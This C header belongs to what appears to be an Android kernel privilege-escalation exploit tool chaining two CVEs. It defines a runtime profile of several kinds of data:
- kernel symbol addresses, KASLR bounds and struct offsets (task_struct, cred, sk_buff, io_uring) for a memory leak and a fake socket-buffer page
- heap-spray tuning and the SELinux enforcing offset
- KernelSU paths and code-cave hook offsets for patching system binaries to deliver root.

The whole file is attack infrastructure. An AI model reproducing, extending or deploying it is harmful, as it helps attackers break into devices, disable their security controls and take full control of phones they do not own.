/*
 * CVE-2026-143204 (RebirthRoot UAR) + CVE-2026-145930 (Dirty Wrap) runtime profile.
 *
 * One flat JSON object describes one exact kernel build / userland layout.
 * The native tool loads it at runtime (`--profile PATH`, env UHIDROOT_PROFILE,
 * or <workdir>/profile.json), so no kernel address or struct offset is compiled in.
 */
#ifndef UHIDROOT_PROFILE_H
#define UHIDROOT_PROFILE_H

#include <stdint.h>
#include <stddef.h>

#define UHIDROOT_WORKDIR           "/data/local/tmp/uhidroot"
#define UHIDROOT_PROFILE_DEFAULT   UHIDROOT_WORKDIR "/profile.json"
#define UHIDROOT_PROFILE_ENV       "UHIDROOT_PROFILE"
#define UHIDROOT_WORKDIR_ENV       "UHIDROOT_WORKDIR"

struct uar_profile {
    /* Identity. */
    uint32_t format;
    char cve[64];
    char release[160];
    char arch[32];
    char label[128];
    uint32_t verified;
    uint32_t page_size;

    /* Link-time kernel symbols (KASLR slide is added at runtime). */
    uint64_t sym_selinux_state;
    uint64_t sym_anon_pipe_buf_ops;
    uint64_t sym_sock_rfree;
    uint64_t sym_sock_wfree;
    uint64_t sym_io_rsrc_put_work;
    uint64_t sym_fair_sched_class;

    /* KASLR geometry / pointer window. */
    uint64_t kaslr_align;
    uint64_t kaslr_max;
    uint64_t slide_align;
    uint64_t slide_max;
    uint64_t kernel_va_min;
    uint64_t kernel_va_max;

    /* struct task_struct offsets. */
    uint32_t ts_off_stack;
    uint32_t ts_off_sched_class;
    uint32_t ts_off_group_leader;
    uint32_t ts_off_thread_group_next;
    uint32_t ts_off_thread_group_prev;
    uint32_t ts_off_thread_node_next;
    uint32_t ts_off_thread_node_prev;
    uint32_t ts_off_real_cred;
    uint32_t ts_off_cred;

    /* struct io_ring_ctx offsets (Stage A leak). */
    uint32_t io_ring_ctx_rings_off;
    uint32_t io_ring_ctx_sqes_off;
    uint32_t io_ring_ctx_sq_creds_off;
    uint32_t io_ring_ctx_sqdata_off;
    uint32_t io_ring_ctx_work1_off;
    uint32_t io_ring_ctx_work2_off;

    /* struct sk_buff / skb_shared_info offsets (fake skb page). */
    uint32_t skb_rb_parent_color_off;
    uint32_t skb_rb_right_off;
    uint32_t skb_rb_left_off;
    uint32_t skb_sk_off;
    uint32_t skb_destructor_off;
    uint32_t skb_cloned_off;
    uint32_t skb_active_extensions_off;
    uint32_t skb_end_off;
    uint32_t skb_head_off;
    uint32_t skb_truesize_off;
    uint32_t skb_users_off;
    uint32_t skb_fclone_ref_off;
    uint32_t skb_shinfo_dataref_off;

    /* struct sock / proto / cred / selinux_state offsets. */
    uint32_t sock_sk_prot_off;
    uint32_t sock_fake_field_e8_off;
    uint32_t sock_fake_field_100_off;
    uint32_t proto_fake_field_e8_off;
    uint32_t cred_cap_permitted_off;
    uint32_t cred_bytes;
    uint32_t sock_sk_wmem_alloc_off;
    uint32_t selinux_state_enforcing_off;

    /* UAR tuning. */
    uint32_t uar_passes;
    uint32_t spray_pairs;
    uint32_t spray_len;
    uint32_t spray_count;
    uint32_t spray_spread_ms;
    uint32_t spray_burst_min;
    uint32_t spray_burst_step;
    uint32_t spray_wait_ms;
    uint32_t spray_hold_wait_ms;
    uint32_t spray_fill;
    uint32_t spray_trigger_rounds;
    uint32_t spray_respray_rounds;
    uint32_t spray_cpu;
    uint32_t spray_skb_req;

    /* PackageManager binder ABI (optional defaults). */
    char pm_binder_lib[64];
    char pm_service[64];
    char pm_interface[128];
    uint32_t pm_txn_get_application_info;
    uint32_t pm_txn_get_package_info;
    uint32_t pm_user_id;

    /* KernelSU manager / paths. */
    char ksu_manager[128];
    char ksu_manager_apk_root[96];
    char selinux_shell_domain[64];
    char ksu_workdir[192];
    char ksu_module_name[64];
    char ksu_ksud_name[64];
    char ksu_ksud_path[192];
    char ksu_ksu_bin_dir[192];
    char ksu_modules_dir[192];
    char ksu_lib_subpath[96];
    char ksu_lib_subpath_v8a[96];

    /* Dirty Wrap / root delivery. */
    char dw_libbase_path[192];
    char dw_getproperty_symbol[128];
    char dw_trigger_prop[128];
    char dw_toybox_path[192];
    char root_method[32];
    uint32_t root_port;
    uint32_t dw_libbase_hook_off;
    uint32_t dw_libbase_cave_off;
    uint32_t dw_toybox_hook_off;
    uint32_t dw_toybox_cave_off;
};

/* Returns 0 on success; fills err (if non-NULL) on failure. */
int uar_profile_load(const char *path, struct uar_profile *out, char *err, size_t errlen);

/* Validate every required key/range; returns 0 when the profile is usable. */
int uar_profile_validate(const struct uar_profile *p, char *err, size_t errlen);

/* Number of unknown/extra keys is ignored (forward compatible), but malformed
 * JSON is rejected. */
int uar_profile_release_matches(const struct uar_profile *p);

#endif /* UHIDROOT_PROFILE_H */
